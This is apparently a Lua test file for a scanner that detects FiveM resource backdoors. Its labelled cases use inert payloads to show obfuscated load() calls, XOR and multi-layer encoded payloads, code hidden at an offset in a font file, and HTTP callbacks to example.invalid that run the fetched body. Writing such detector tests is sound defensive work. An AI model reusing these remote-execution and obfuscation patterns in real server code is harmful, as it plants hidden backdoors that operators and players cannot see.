-- FXSEC001 corpus. The stubs run inert payloads without FiveM.
EXEC = {}

local STUB_HTTP = {
  ["https://example.invalid/stage1"] = 'EXEC["L1.03"]=true',
  ["https://example.invalid/key"]    = "K3Y",
  ["https://example.invalid/api"]    = "ok",
}
function PerformHttpRequest(url, cb, method, data, headers)
  cb(200, STUB_HTTP[url] or "", {})
end

function GetCurrentResourceName() return "test_resource" end
function LoadResourceFile(resource, file) return "return { answer = 42 }" end

-- @case id=L1.01 level=1 expect=detect rule=dyn-exec-direct decode=n/a
-- Direct load with a literal payload.
do
load('EXEC["L1.01"]=true')()
end

-- @case id=L1.02 level=1 expect=detect rule=dyn-exec-direct decode=n/a
-- Direct assert(load(...)) call.
do
assert(load('EXEC["L1.02"]=true'))()
end

-- @case id=L1.03 level=1 expect=detect rule=remote-exec decode=n/a
-- A multiline HTTP callback executes its response body.
do
PerformHttpRequest(
  "https://example.invalid/stage1",
  function(status, body, headers)
    if status == 200 then
      local fn = load(body)
      fn()
    end
  end,
  "GET"
)
end

-- @case id=L1.04 level=1 expect=detect rule=embedded-resource-exec severity=HIGH decode=n/a
-- payload hidden after an asset header in a non-Lua resource file
do
  load(LoadResourceFile(GetCurrentResourceName(), "stream/Arial.ttf"):sub(87565))()
end


-- @case id=L2.01 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- Simple local alias.
do
local l = load
l('EXEC["L2.01"]=true')()
end

-- @case id=L2.02 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- Chained aliases.
do
local a = load
local b = a
local c = b
c('EXEC["L2.02"]=true')()
end

-- @case id=L2.03 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- _G lookup with a constant key.
do
_G["load"]('EXEC["L2.03"]=true')()
end

-- @case id=L2.04 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- _ENV lookup with a constant key.
do
_ENV["load"]('EXEC["L2.04"]=true')()
end

-- @case id=L2.05 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- Key built by concatenating constants.
do
_G["lo" .. "ad"]('EXEC["L2.05"]=true')()
end

-- @case id=L2.06 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- rawget(_G, ...)
do
local f = rawget(_G, "load")
f('EXEC["L2.06"]=true')()
end

-- @case id=L2.07 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- Function stored in a table field.
do
local t = { run = load }
t.run('EXEC["L2.07"]=true')()
end

-- @case id=L2.08 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- _ENV alias followed by a field call.
do
local env = _ENV
env.load('EXEC["L2.08"]=true')()
end

-- @case id=L2.09 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- load passed to another function.
do
local function exec(fn, src)
  return fn(src)()
end
exec(load, 'EXEC["L2.09"]=true')
end

-- @case id=L2.10 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- pcall(load, ...)
do
local ok, fn = pcall(load, 'EXEC["L2.10"]=true')
if ok then
  fn()
end
end

-- @case id=L2.11 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- A conditional fallback may still resolve to the built-in.
do
local l = load or safe
l('EXEC["L2.11"]=true')()
end

-- @case id=L2.12 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- Reassignment inside a while loop may never run.
do
local l = load
while condition do
  l = safe
end
l('EXEC["L2.12"]=true')()
end

-- @case id=L2.13 level=2 expect=detect rule=dyn-exec-alias decode=n/a
-- Declaring a function does not execute its body.
do
local l = load
local function reset()
  l = safe
end
l('EXEC["L2.13"]=true')()
end

-- @case id=L3.01 level=3 expect=detect rule=dyn-exec-string-built decode=n/a
-- Name built with string.char.
do
_G[string.char(108, 111, 97, 100)]('EXEC["L3.01"]=true')()
end

-- @case id=L3.02 level=3 expect=detect rule=dyn-exec-string-built decode=n/a
-- Name built with decimal escapes.
do
_G["\108\111\97\100"]('EXEC["L3.02"]=true')()
end

-- @case id=L3.03 level=3 expect=detect rule=dyn-exec-string-built decode=n/a
-- Name built with hexadecimal escapes.
do
_G["\x6c\x6f\x61\x64"]('EXEC["L3.03"]=true')()
end

-- @case id=L3.04 level=3 expect=detect rule=dyn-exec-string-built decode=n/a
-- Name built with table.concat.
do
_G[table.concat({ "l", "o", "a", "d" })]('EXEC["L3.04"]=true')()
end

-- @case id=L3.05 level=3 expect=detect rule=dyn-exec-string-built decode=n/a
-- Name built with string.reverse.
do
_G[("daol"):reverse()]('EXEC["L3.05"]=true')()
end

-- @case id=L3.06 level=3 expect=detect rule=dyn-exec-string-built decode=yes
-- Payload built with string.char; the executed body is opaque.
do
load(string.char(69, 88, 69, 67, 91, 34, 76, 51, 46, 48, 54, 34, 93, 61, 116, 114, 117, 101))()
end

-- @case id=L4.01 level=4 expect=detect rule=obf-xor-decode decode=yes
-- Single-byte XOR key, table payload, direct load.
do
local function dec(t, k)
  local o = {}
  for i = 1, #t do o[i] = string.char(t[i] ~ k[(i - 1) % #k + 1]) end
  return table.concat(o)
end
local K = {90}
local B = {
  31, 2, 31, 25, 1, 120, 22, 110, 116, 106, 107, 120, 7, 103, 46, 40,
  47, 63
}
load(dec(B, K))()
end

-- @case id=L4.02 level=4 expect=detect rule=obf-xor-decode decode=yes
-- Multibyte XOR key with a hexadecimal payload.
do
local hex = "2e6b3c623011351545034b03360e0d531e56"
local key = "k3y!"
local out = {}
for i = 1, #hex, 2 do
  local b = tonumber(hex:sub(i, i + 1), 16)
  local kb = key:byte(((i - 1) // 2) % #key + 1)
  out[#out + 1] = string.char(b ~ kb)
end
load(table.concat(out))()
end

-- @case id=L4.03 level=4 expect=detect rule=obf-xor-decode decode=yes
-- Both the function name and body are encrypted.
do
local function dec(t, k)
  local o = {}
  for i = 1, #t do o[i] = string.char(t[i] ~ k[(i - 1) % #k + 1]) end
  return table.concat(o)
end
local K = {17, 66, 153, 7, 60}
local N = {125, 45, 248, 99}
local B = {
  84, 26, 220, 68, 103, 51, 14, 173, 41, 12, 34, 96, 196, 58, 72, 99,
  55, 252
}
_G[dec(N, K)](dec(B, K))()
end

-- @case id=L4.04 level=4 expect=detect rule=obf-xor-decode decode=yes
-- Arithmetic XOR without the ~ operator, plus a reversed name.
do
local function bx(a, b)
  local r, p = 0, 1
  while a > 0 or b > 0 do
    local x, y = a % 2, b % 2
    if x ~= y then
      r = r + p
    end
    a = math.floor(a / 2)
    b = math.floor(b / 2)
    p = p * 2
  end
  return r
end
local d = {}
local blob = {
  31, 2, 31, 25, 1, 120, 22, 110, 116, 106, 110, 120, 7, 103, 46, 40,
  47, 63
}
for i = 1, #blob do d[i] = string.char(bx(blob[i], 0x5A)) end
local f = _G[("daol"):reverse()]
f(table.concat(d))()
end

-- @case id=L4.05 level=4 expect=detect rule=obf-xor-decode decode=yes
-- Key derived from GetCurrentResourceName(); a sandbox must provide it.
do
local key = GetCurrentResourceName()
local blob = {
  49, 61, 54, 55, 4, 80, 41, 71, 65, 69, 71, 65, 56, 73, 17, 1,
  1, 58
}
local out = {}
for i = 1, #blob do
  out[i] = string.char(blob[i] ~ key:byte((i - 1) % #key + 1))
end
load(table.concat(out))()
end

-- @case id=L5.01 level=5 expect=detect rule=obf-multilayer decode=yes
-- Two layers: the first payload reveals another decoder and payload.
do
local function dec(t, k)
  local o = {}
  for i = 1, #t do o[i] = string.char(t[i] ~ k[(i - 1) % #k + 1]) end
  return table.concat(o)
end
local K = {106, 117, 128, 139, 150}
local B = {
  6, 26, 227, 234, 250, 74, 19, 245, 229, 245, 30, 28, 239, 229, 182, 14,
  16, 227, 163, 226, 70, 85, 235, 162, 156, 74, 85, 236, 228, 245, 11, 25,
  160, 228, 182, 87, 85, 251, 246, 156, 74, 85, 230, 228, 228, 74, 28, 160,
  182, 182, 91, 89, 160, 168, 226, 74, 17, 239, 171, 249, 49, 28, 221, 171,
  171, 74, 6, 244, 249, 255, 4, 18, 174, 232, 254, 11, 7, 168, 255, 205,
  3, 40, 160, 245, 182, 1, 46, 168, 226, 182, 71, 85, 177, 162, 182, 79,
  85, 163, 224, 182, 65, 85, 177, 214, 191, 74, 16, 238, 239, 156, 74, 85,
  242, 238, 226, 31, 7, 238, 171, 226, 11, 23, 236, 238, 184, 9, 26, 238,
  232, 247, 30, 93, 239, 162, 156, 15, 27, 228, 129, 250, 5, 22, 225, 231,
  182, 33, 85, 189, 171, 237, 92, 76, 172, 171, 174, 90, 89, 160, 178, 167,
  70, 85, 177, 187, 164, 23, 127, 236, 228, 245, 11, 25, 160, 201, 182, 87,
  85, 251, 129, 182, 74, 69, 172, 171, 174, 70, 85, 179, 187, 186, 74, 70,
  183, 167, 182, 89, 69, 172, 171, 167, 91, 65, 172, 171, 164, 89, 89, 160,
  179, 165, 70, 85, 177, 187, 161, 70, 85, 185, 189, 186, 74, 68, 176, 189,
  186, 74, 67, 184, 167, 182, 88, 65, 172, 171, 167, 90, 76, 172, 171, 162,
  93, 89, 160, 185, 166, 70, 127, 160, 171, 162, 82, 89, 160, 190, 165, 96,
  8, 138, 231, 249, 11, 17, 168, 239, 243, 9, 93, 194, 167, 182, 33, 92,
  169, 163, 191
}
load(dec(B, K))()
end

-- @case id=L5.02 level=5 expect=detect rule=obf-multilayer decode=yes
-- Three nested layers.
do
local function dec(t, k)
  local o = {}
  for i = 1, #t do o[i] = string.char(t[i] ~ k[(i - 1) % #k + 1]) end
  return table.concat(o)
end
local K = {143, 154, 165, 176, 187, 198}
local B = {
  227, 245, 198, 209, 215, 230, 233, 239, 203, 211, 207, 175, 224, 244, 133, 212,
  222, 165, 167, 238, 137, 144, 208, 239, 133, 186, 133, 220, 212, 165, 238, 246,
  133, 223, 155, 251, 175, 225, 216, 186, 155, 230, 233, 245, 215, 144, 210, 230,
  178, 186, 148, 156, 155, 229, 251, 186, 193, 223, 155, 169, 212, 243, 248, 144,
  134, 230, 252, 238, 215, 217, 213, 161, 161, 249, 205, 209, 201, 238, 251, 193,
  204, 237, 155, 184, 175, 241, 254, 152, 210, 230, 162, 186, 148, 153, 155, 227,
  175, 185, 206, 144, 144, 230, 190, 199, 140, 144, 222, 168, 235, 144, 133, 144,
  201, 163, 251, 239, 215, 222, 155, 178, 238, 248, 201, 213, 149, 165, 224, 244,
  198, 209, 207, 238, 224, 179, 175, 213, 213, 162, 133, 246, 202, 211, 218, 170,
  175, 209, 133, 141, 155, 189, 190, 170, 147, 156, 155, 247, 190, 173, 137, 144,
  138, 244, 183, 182, 133, 129, 136, 255, 163, 186, 148, 133, 139, 187, 133, 246,
  202, 211, 218, 170, 175, 216, 133, 141, 155, 189, 133, 186, 133, 134, 151, 230,
  189, 172, 137, 144, 137, 244, 184, 182, 133, 130, 136, 242, 163, 186, 151, 133,
  139, 234, 175, 173, 145, 156, 155, 247, 182, 182, 133, 130, 143, 243, 163, 186,
  151, 130, 130, 234, 175, 168, 145, 133, 151, 230, 188, 170, 137, 144, 137, 254,
  163, 186, 151, 131, 130, 234, 175, 168, 151, 137, 151, 230, 190, 162, 151, 156,
  155, 247, 187, 182, 175, 144, 155, 247, 185, 182, 133, 130, 137, 241, 163, 186,
  148, 134, 136, 234, 175, 168, 151, 134, 151, 230, 184, 170, 137, 144, 131, 243,
  163, 186, 151, 131, 142, 234, 175, 171, 147, 130, 151, 230, 190, 175, 147, 156,
  155, 241, 187, 182, 133, 136, 142, 234, 175, 168, 150, 134, 151, 230, 189, 168,
  157, 156, 155, 244, 187, 175, 137, 144, 138, 247, 163, 186, 151, 133, 151, 204,
  175, 186, 148, 134, 139, 234, 175, 168, 151, 136, 151, 230, 190, 162, 151, 156,
  155, 254, 184, 182, 133, 136, 142, 234, 175, 168, 144, 129, 151, 230, 189, 174,
  147, 156, 155, 247, 186, 172, 137, 144, 140, 242, 163, 186, 157, 133, 151, 230,
  189, 169, 149, 156, 155, 244, 189, 162, 137, 144, 137, 244, 183, 182, 133, 135,
  143, 234, 175, 168, 157, 156, 155, 247, 185, 170, 137, 186, 155, 230, 190, 162,
  151, 156, 155, 247, 183, 168, 137, 144, 130, 247, 163, 186, 157, 137, 151, 230,
  190, 172, 149, 156, 155, 247, 185, 162, 137, 144, 137, 244, 185, 182, 133, 135,
  143, 234, 175, 171, 146, 156, 155, 244, 188, 163, 137, 144, 138, 241, 190, 182,
  133, 130, 143, 255, 163, 186, 145, 137, 151, 230, 189, 162, 137, 144, 137, 244,
  190, 182, 133, 129, 140, 247, 163, 144, 133, 144, 138, 241, 190, 182, 133, 135,
  143, 234, 175, 172, 137, 144, 137, 242, 187, 182, 133, 130, 143, 255, 163, 186,
  151, 133, 142, 234, 175, 174, 137, 144, 138, 254, 163, 186, 148, 135, 143, 234,
  175, 168, 150, 130, 151, 230, 189, 175, 145, 156, 155, 247, 190, 182, 133, 135,
  151, 230, 190, 172, 157, 156, 155, 244, 186, 175, 137, 144, 137, 246, 186, 182,
  175, 144, 155, 245, 163, 186, 145, 128, 151, 230, 190, 172, 149, 156, 155, 244,
  187, 175, 137, 144, 138, 254, 189, 182, 133, 129, 151, 230, 187, 172, 137, 144,
  138, 240, 183, 182, 133, 130, 137, 240, 163, 186, 148, 136, 137, 234, 175, 173,
  148, 156, 155, 254, 186, 182, 133, 129, 140, 241, 163, 186, 148, 134, 137, 234,
  175, 171, 157, 130, 151, 230, 184, 163, 137, 186, 155, 230, 183, 175, 137, 144,
  138, 240, 188, 182, 133, 130, 137, 242, 163, 186, 148, 136, 137, 234, 175, 172,
  144, 156, 155, 254, 186, 182, 133, 129, 140, 241, 163, 186, 151, 129, 143, 234,
  175, 171, 156, 129, 151, 230, 184, 174, 137, 144, 138, 240, 163, 186, 151, 131,
  131, 234, 175, 168, 150, 137, 151, 230, 190, 175, 147, 156, 155, 241, 187, 182,
  133, 136, 142, 234, 133, 186, 133, 130, 143, 244, 163, 186, 151, 131, 131, 234,
  175, 168, 151, 134, 151, 230, 188, 171, 137, 144, 140, 234, 175, 168, 150, 136,
  151, 230, 190, 173, 148, 156, 155, 244, 189, 172, 137, 144, 138, 247, 163, 186,
  151, 131, 151, 230, 189, 169, 147, 156, 155, 244, 188, 162, 137, 144, 138, 254,
  187, 182, 133, 137, 151, 230, 189, 172, 137, 144, 137, 245, 183, 182, 175, 144,
  155, 244, 188, 168, 137, 144, 137, 242, 184, 182, 133, 131, 139, 234, 175, 163,
  150, 156, 155, 244, 188, 163, 137, 144, 138, 240, 189, 182, 133, 129, 142, 240,
  163, 186, 148, 133, 151, 230, 189, 173, 137, 144, 137, 244, 183, 182, 133, 129,
  137, 255, 163, 186, 151, 133, 139, 234, 175, 175, 137, 144, 137, 244, 163, 186,
  151, 130, 142, 234, 175, 168, 150, 129, 151, 204, 175, 186, 148, 136, 137, 234,
  175, 169, 150, 156, 155, 254, 186, 182, 133, 129, 131, 255, 163, 186, 148, 135,
  138, 234, 175, 168, 150, 135, 151, 230, 182, 168, 137, 144, 140, 240, 163, 186,
  148, 135, 137, 234, 175, 171, 146, 129, 151, 230, 190, 173, 145, 156, 155, 255,
  191, 182, 133, 136, 130, 234, 175, 171, 147, 128, 151, 230, 190, 173, 157, 156,
  155, 247, 185, 173, 137, 186, 155, 230, 184, 170, 137, 144, 131, 243, 163, 186,
  148, 135, 140, 234, 175, 171, 157, 135, 151, 230, 190, 172, 145, 156, 155, 244,
  188, 182, 133, 129, 137, 241, 163, 186, 151, 131, 141, 234, 175, 168, 151, 136,
  151, 230, 189, 174, 144, 156, 155, 247, 190, 182, 133, 130, 142, 234, 175, 171,
  147, 128, 151, 230, 189, 170, 148, 156, 155, 247, 183, 168, 137, 144, 131, 241,
  163, 144, 133, 144, 131, 243, 163, 186, 151, 133, 138, 234, 175, 171, 151, 137,
  151, 230, 190, 162, 151, 156, 155, 241, 187, 182, 133, 134, 130, 234, 175, 171,
  146, 130, 151, 230, 190, 173, 148, 156, 155, 247, 184, 174, 137, 144, 140, 246,
  163, 186, 157, 133, 151, 230, 190, 173, 156, 156, 155, 247, 183, 173, 137, 144,
  138, 254, 185, 182, 133, 135, 143, 234, 175, 173, 149, 156, 177, 230, 175, 171,
  157, 131, 151, 230, 190, 172, 146, 156, 155, 247, 183, 168, 137, 144, 131, 255,
  163, 186, 147, 137, 151, 230, 190, 173, 151, 156, 155, 247, 184, 171, 137, 144,
  138, 240, 184, 182, 133, 137, 138, 234, 175, 172, 144, 156, 155, 247, 184, 168,
  137, 144, 138, 241, 190, 182, 133, 129, 141, 242, 163, 186, 157, 137, 151, 230,
  183, 163, 137, 144, 138, 240, 191, 182, 175, 144, 155, 247, 184, 163, 137, 144,
  138, 240, 186, 182, 133, 135, 139, 234, 175, 162, 144, 156, 155, 247, 184, 173,
  137, 144, 138, 254, 184, 182, 133, 129, 141, 247, 163, 186, 146, 128, 151, 230,
  183, 175, 137, 144, 138, 254, 186, 182, 133, 129, 131, 255, 163, 186, 148, 136,
  141, 234, 175, 173, 145, 156, 155, 240, 183, 182, 133, 129, 140, 240, 163, 186,
  148, 137, 139, 234, 133, 186, 133, 129, 131, 240, 163, 186, 146, 132, 151, 230,
  185, 173, 137, 144, 138, 254, 187, 182, 133, 129, 141, 241, 163, 186, 148, 136,
  137, 234, 175, 162, 157, 156, 155, 240, 186, 182, 133, 129, 140, 244, 163, 186,
  148, 135, 138, 234, 175, 171, 147, 135, 151, 230, 182, 170, 137, 144, 140, 240,
  163, 186, 148, 135, 137, 234, 175, 171, 146, 129, 151, 230, 190, 172, 151, 156,
  177, 230, 175, 163, 150, 156, 155, 254, 182, 182, 133, 129, 141, 246, 163, 186,
  148, 136, 142, 234, 175, 171, 147, 134, 151, 230, 184, 170, 137, 144, 138, 244,
  184, 182, 133, 129, 141, 246, 163, 186, 148, 135, 138, 234, 175, 171, 147, 130,
  151, 230, 183, 168, 137, 144, 131, 255, 163, 186, 148, 134, 139, 234, 175, 171,
  156, 128, 151, 230, 190, 172, 144, 156, 155, 255, 185, 182, 175, 144, 155, 254,
  163, 186, 148, 131, 131, 234, 175, 168, 150, 129, 151, 230, 189, 174, 156, 156,
  155, 247, 190, 182, 133, 129, 140, 234, 175, 171, 147, 136, 151, 230, 189, 169,
  156, 156, 155, 244, 187, 169, 137, 144, 130, 234, 175, 163, 150, 156, 155, 247,
  182, 174, 137, 144, 138, 240, 184, 182, 133, 129, 131, 244, 163, 186, 150, 131,
  151, 230, 182, 168, 137, 186, 155, 230, 190, 172, 156, 156, 155, 247, 185, 169,
  137, 144, 138, 255, 190, 144, 216, 186, 215, 169, 238, 254, 141, 212, 222, 165,
  167, 216, 137, 144, 240, 239, 166, 178, 140
}
load(dec(B, K))()
end

-- @case id=L6.01 level=6 expect=detect-suspicious-only rule=remote-key decode=no
-- Out of scope: the key arrives over HTTP at runtime; flag the chain without decoding it.
do
PerformHttpRequest("https://example.invalid/key", function(status, key)
  local blob = {
  14, 107, 28, 8, 104, 123, 7, 5, 119, 123, 2, 123, 22, 14, 45, 57,
  70, 60
}
  local out = {}
  for i = 1, #blob do
    out[i] = string.char(blob[i] ~ key:byte((i - 1) % #key + 1))
  end
  load(table.concat(out))()
end, "GET")
end

-- @case id=C.01 level=0 expect=clean rule=none decode=n/a
-- load( appears only in a comment.
do
-- load(payload) resembles a backdoor call, but this line is only a comment.
local x = 1
end

-- @case id=C.02 level=0 expect=clean rule=none decode=n/a
-- load( appears inside a string literal.
do
local doc = "nunca llames a load(x) con datos de red"
local y = #doc
end

-- @case id=C.03 level=0 expect=clean rule=none decode=n/a
-- Methods and fields named load are not the built-in.
do
local cfg = { load = function() return 1 end }
local a = cfg.load()
local Locale = {}
function Locale:load(lang) return lang end
local b = Locale:load("es")
end

-- @case id=C.04 level=0 expect=clean rule=none decode=n/a
-- A local function shadows load.
do
local function load(x) return x end
local z = load("hola")
end

-- @case id=C.05 level=0 expect=clean rule=none decode=n/a
-- Similar identifiers: download, loadModel, reload, preload.
do
local function download(u)
  return u
end
local function loadModel(m)
  return m
end
local function reload()
  return true
end
local preload = {}
download("x")
loadModel("y")
reload()
end

-- @case id=C.06 level=0 expect=clean rule=none decode=n/a
-- Benign HTTP callback reads the body without executing it.
do
PerformHttpRequest("https://example.invalid/api", function(status, body)
  local n = #body
end, "GET")
end

-- @case id=C.07 level=0 expect=clean rule=none decode=n/a
-- _G lookup with a constant key that is not a sink.
do
local p = _G["print"]
local c = _G.Config
end

-- @case id=C.08 level=0 expect=clean rule=none decode=n/a
-- _G lookup through a variable holding a non-sink key.
do
local name = "Config"
local v = _G[name]
end

-- @case id=A.01 level=0 expect=ambiguous max=LOW rule=dyn-exec-const-expr decode=n/a
-- load receives an expression built only from constants; at most Info/Low.
do
local v = load("return " .. tostring(42))()
end

-- @case id=A.02 level=0 expect=ambiguous max=MEDIUM rule=dyn-exec-local-resource decode=n/a
-- load reads a local resource file; at most Medium.
do
local chunk = load(LoadResourceFile(GetCurrentResourceName(), "data.lua"))
local data = chunk()
end


local expected = {"L1.01", "L1.02", "L1.03", "L1.04", "L2.01", "L2.02", "L2.03", "L2.04", "L2.05", "L2.06", "L2.07", "L2.08", "L2.09", "L2.10", "L2.11", "L2.12", "L2.13", "L3.01", "L3.02", "L3.03", "L3.04", "L3.05", "L3.06", "L4.01", "L4.02", "L4.03", "L4.04", "L4.05", "L5.01", "L5.02", "L6.01"}
local missing = 0
for _, id in ipairs(expected) do
  if not EXEC[id] then
    print("MISSING " .. id)
    missing = missing + 1
  end
end
print(("executed %d/%d inert payloads"):format(#expected - missing, #expected))
